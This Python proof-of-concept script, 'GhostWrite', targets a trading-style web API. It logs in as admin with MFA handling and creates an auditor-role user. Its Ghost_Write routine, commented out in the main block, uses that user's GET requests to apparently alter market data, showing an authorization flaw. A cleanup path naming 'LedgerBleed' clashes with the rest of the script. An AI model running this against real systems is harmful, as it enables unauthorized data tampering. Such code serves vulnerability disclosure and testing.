# === IMPORTS === #

import os
import sys
import time
import pyotp
import requests
from pwn import log
from dotenv import load_dotenv, set_key, unset_key

# === VARIABLES === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL= os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[90m  ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗\033[91m██╗    ██╗██████╗ ██╗████████╗███████╗\033[0m
\033[90m ██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝\033[91m██║    ██║██╔══██╗██║╚══██╔══╝██╔════╝\033[0m
\033[90m ██║  ███╗███████║██║   ██║███████╗   ██║   \033[91m██║ █╗ ██║██████╔╝██║   ██║   █████╗  \033[0m
\033[90m ██║   ██║██╔══██║██║   ██║╚════██║   ██║   \033[91m██║███╗██║██╔══██╗██║   ██║   ██╔══╝  \033[0m
\033[90m ╚██████╔╝██║  ██║╚██████╔╝███████║   ██║   \033[91m╚███╔███╔╝██║  ██║██║   ██║   ███████╗\033[0m
\033[90m  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝   \033[91m ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝   ╚═╝   ╚══════╝\033[0m

                              \033[95mdesigned by foxploit\033[0m
  """)

def admin_login():
  tokens = []
  admin_progress = log.progress("Trying login on admin account")
  time.sleep(1)
  admin_session = requests.Session()
  r      = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"})
  if r.status_code == 200:
    csrf = admin_session.cookies.get("gtx_csrf")
    jwt  = admin_session.cookies.get("gtx_session")
    if csrf != None and jwt != None:
      tokens.append(jwt)
      tokens.append(csrf)
      admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
    else:
      admin_progress.failure("No Tokens were obtained")
      sys.exit(1)
  else:
    if "MFA_REQUIRED" in r.text:
      TOTP_CODE = os.getenv("TOTP_CODE")
      r           = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(TOTP_CODE).now()}"}) # type: ignore
      if r.status_code == 200:
        csrf = admin_session.cookies.get("gtx_csrf")
        jwt  = admin_session.cookies.get("gtx_session")
        if csrf != None and jwt != None:
          tokens.append(jwt)
          tokens.append(csrf)
          admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
        else:
          admin_progress.failure("No Tokens were obtained")
          sys.exit(1)
      else:
        admin_progress.failure("Login on admin account failed")
        sys.exit(1)
    else:
      admin_progress.failure("Login on admin account failed")
      sys.exit(1)
  return admin_session, tokens

def create_test_user(admin_session, tokens):
  create_process = log.progress("Creating Auditor Role user")
  time.sleep(1)
  if os.getenv("TOTP") != 'True':
    totp_r = admin_session.post(f"http://{URL}:8080/api/mfa/setup", json={}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    data   = totp_r.json()
    secret = data["secret"]
    set_key("GhostWrite/.env", "TOTP", f"True")
    os.environ["TOTP"] = "True"
    set_key("GhostWrite/.env", "TOTP_CODE", f"{secret}")
    os.environ["TOTP_CODE"] = secret
    code   = pyotp.TOTP(secret).now() # type: ignore
    admin_session.post(f"http://{URL}:8080/api/mfa/enable", json={"code": f"{code}"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    admin_session, tokens = admin_login()
  def check_user_status():
    is_user_created = False
    user_cr = admin_session.get(f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"})
    data = user_cr.json()
    for user in data:
      if user["email"] == "ghostwrite@ghostwrite.com":
        is_user_created = True
        create_process.success("\033[92mUser GhostWrite was created successfully\033[0m")
        break
    return is_user_created
  if check_user_status() != True:
    admin_session.post(f"http://{URL}:8080/api/users", json={"display_name": "GhostWrite", "email": "GhostWrite@GhostWrite.com", "password": f"{ADMIN_PASS}", "role": "auditor"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    if check_user_status() != True:
      create_process.failure("Auditor Role user was not created")
      sys.exit(1)

def Ghost_Write():
  ghost   = log.progress("Executing PoC")
  time.sleep(1)
  tokens = []
  ghost_session = requests.Session()
  r = ghost_session.post(f"http://{URL}:8080/api/login", json={"email": "GhostWrite@GhostWrite.com", "password": f"{ADMIN_PASS}"})
  if r.status_code == 200:
    csrf = ghost_session.cookies.get("gtx_csrf")
    jwt  = ghost_session.cookies.get("gtx_session")
    tokens.append(jwt)
    tokens.append(csrf)
    ghost.success("\033[92mGhostWrite Login was successfull\033[0m")
    time.sleep(1)
  else:
    ghost.failure("Login on GhostWrite account failed")
    sys.exit(1)
  ghost_session.get(f"http://{URL}:8080/api/market-data", headers={"X-CSRF-Token": f"{tokens[1]}"})
  market_data_r = ghost_session.get(f"http://{URL}:8080/api/market-data")
  market_data = market_data_r.json()
  log.info(f"Market Data Before PoC: \033[95m{market_data_r.text}\033[0m")
  for i in range(len(market_data)):
    ghost_session.get(f"http://{URL}:8080/api/market/{market_data[i]["symbol"]}")
  market_data_r = ghost_session.get(f"http://{URL}:8080/api/market-data")
  log.info(f"Market Data After PoC: \033[95m{market_data_r.text}\033[0m")
  log.success("PoC was successfully executed")


if __name__ == "__main__":
  try:
    print_banner()
    admin_session, tokens = admin_login()
    time.sleep(1)
    create_test_user(admin_session, tokens)
    #Ghost_Write()
  except (KeyError, TypeError):
    log.failure("Previous .env key are present on .env file, the programm will proceed to clean them")
    for k in ("TOTP", "TOTP_CODE"):
        unset_key("LedgerBleed/.env", k)
        os.environ.pop(k, None)
    time.sleep(1)
    SECRETS = load_dotenv()
    admin_session, tokens = admin_login()
    time.sleep(1)
    create_test_user(admin_session, tokens)
    #Ghost_Write()
